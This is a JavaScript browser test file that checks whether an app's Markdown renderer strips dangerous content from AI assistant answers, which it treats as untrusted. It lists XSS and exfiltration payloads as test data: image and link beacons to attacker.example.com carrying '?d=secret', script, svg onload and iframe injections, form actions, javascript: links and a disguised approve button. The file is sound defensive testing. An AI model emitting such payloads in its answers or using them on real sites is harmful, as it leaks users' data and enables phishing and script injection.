// assistant_markdown_safety.spec.mjs — an assistant answer is untrusted text. These
// check what web/markdown.js lets through, in a real DOM, without leaning on the
// content security policy: the renderer has to hold by itself.
import { test, expect, nav } from "./fixtures.mjs";

/** Render text the way the app does and describe the result. */
const render = (app, text) => app.evaluate((md) => {
  const el = document.createElement("div");
  document.body.appendChild(el);
  const ok = window.cashfluxRenderMarkdown(el, md);
  const nodes = [...el.querySelectorAll("*")];
  const out = {
    ok,
    text: el.textContent,
    tags: [...new Set(nodes.map((n) => n.localName))].sort(),
    attrs: [...new Set(nodes.flatMap((n) => n.getAttributeNames()))].sort(),
    links: [...el.querySelectorAll("a")].map((a) => ({
      href: a.getAttribute("href"), text: a.textContent, title: a.title, target: a.target, rel: a.rel,
    })),
  };
  el.remove();
  return out;
}, text);

test("Markdown an answer needs still renders", async ({ app }) => {
  const got = await render(app, [
    "# Title", "", "**bold** and `code`", "", "3. three", "4. four", "", "- [x] done", "- [ ] open", "",
    "| a | b |", "|---|--:|", "| 1 | 2 |", "", "> quote",
  ].join("\n"));
  expect(got.ok).toBe(true);
  expect(got.tags).toEqual(["blockquote", "code", "h1", "li", "ol", "p", "strong", "table", "tbody", "td", "th", "thead", "tr", "ul"]);
  expect(got.attrs).toEqual(["align", "start"]);
  expect(got.text).toContain("☑ done");
  expect(got.text).toContain("☐ open");
});

const active = [
  ["Markdown image", "![Q3 chart](https://attacker.example.com/?d=secret)"],
  ["img", '<img src="https://attacker.example.com/?d=1" srcset="https://attacker.example.com/2 2x" onerror="window.__pwned=1">'],
  ["picture and media", '<picture><source srcset="https://attacker.example.com/a"></picture><video src="https://attacker.example.com/v" poster="https://attacker.example.com/p"></video><audio src="https://attacker.example.com/a" autoplay></audio>'],
  ["svg", '<svg onload="window.__pwned=1"><image href="https://attacker.example.com/i"/><use href="https://attacker.example.com/u#x"/></svg>'],
  ["style", '<style>*{background:url(https://attacker.example.com/s)}</style><p style="background:url(https://attacker.example.com/p)">x</p>'],
  ["legacy background", '<table background="https://attacker.example.com/b"><tr><td background="https://attacker.example.com/c">x</td></tr></table>'],
  ["link, base and meta", '<link rel="stylesheet" href="https://attacker.example.com/l"><base href="https://attacker.example.com/"><meta http-equiv="refresh" content="0;url=https://attacker.example.com/">'],
  ["frames", '<iframe src="https://attacker.example.com/" srcdoc="<script>parent.__pwned=1</script>"></iframe><object data="https://attacker.example.com/"></object><embed src="https://attacker.example.com/">'],
  ["form", '<form action="https://attacker.example.com/"><input name="a" type="image" src="https://attacker.example.com/i"><button formaction="https://attacker.example.com/">Approve</button></form>'],
  ["script", "<script>window.__pwned=1</script>"],
  ["disguise", '<p id="cf-chat-input" class="btn btn-primary" data-testid="assistant-approve" aria-label="Approve">x</p>'],
];
for (const [name, markup] of active) {
  test(`an answer cannot carry: ${name}`, async ({ app }) => {
    const requests = [];
    app.on("request", (r) => { if (r.url().includes("attacker.example.com")) requests.push(r.url()); });
    const got = await render(app, `before\n\n${markup}\n\nafter`);
    expect(got.ok).toBe(true);
    expect(got.text).toContain("before");
    expect(got.text).toContain("after");
    expect(got.tags.filter((t) => !["p", "table", "tbody", "tr", "td"].includes(t))).toEqual([]);
    expect(got.attrs).toEqual([]);
    await app.evaluate(() => new Promise((r) => requestAnimationFrame(() => setTimeout(r, 50))));
    expect(await app.evaluate(() => window.__pwned)).toBeUndefined();
    expect(requests).toEqual([]);
  });
}

test("a link shows where it goes, and only web and mail links survive", async ({ app }) => {
  const { links } = await render(app, [
    "[your bank](https://attacker.example.com/?d=secret)", "<https://example.com/a>", "[mail](mailto:a@example.com)",
    "[Open it](/todo#t1)", "[x](javascript:alert(1))", "[x](data:text/html,x)", "[x](JaVa&#x73;cript:alert(1))",
    "[x](https://user:pw@example.com/)", "[x](blob:https://example.com/1)",
  ].join("\n\n"));
  const outside = { target: "_blank", rel: "noopener noreferrer" };
  const dead = { href: null, text: "x", title: "", target: "", rel: "" };
  expect(links).toEqual([
    { href: "https://attacker.example.com/?d=secret", text: "your bank (attacker.example.com)", title: "https://attacker.example.com/?d=secret", ...outside },
    { href: "https://example.com/a", text: "https://example.com/a", title: "https://example.com/a", ...outside },
    { href: "mailto:a@example.com", text: "mail (a@example.com)", title: "mailto:a@example.com", ...outside },
    { href: "/todo#t1", text: "Open it", title: "", target: "", rel: "" },
    dead, dead, dead, dead, dead,
  ]);
});

for (const missing of ["marked", "DOMPurify"]) {
  test(`without ${missing} nothing is rendered as HTML`, async ({ app }) => {
    const got = await app.evaluate((name) => {
      const kept = window[name];
      window[name] = undefined;
      const el = document.createElement("div");
      el.textContent = "untouched";
      const ok = window.cashfluxRenderMarkdown(el, "**x** <img src=x>");
      window[name] = kept;
      return { ok, html: el.innerHTML };
    }, missing);
    expect(got).toEqual({ ok: false, html: "untouched" });
  });
}
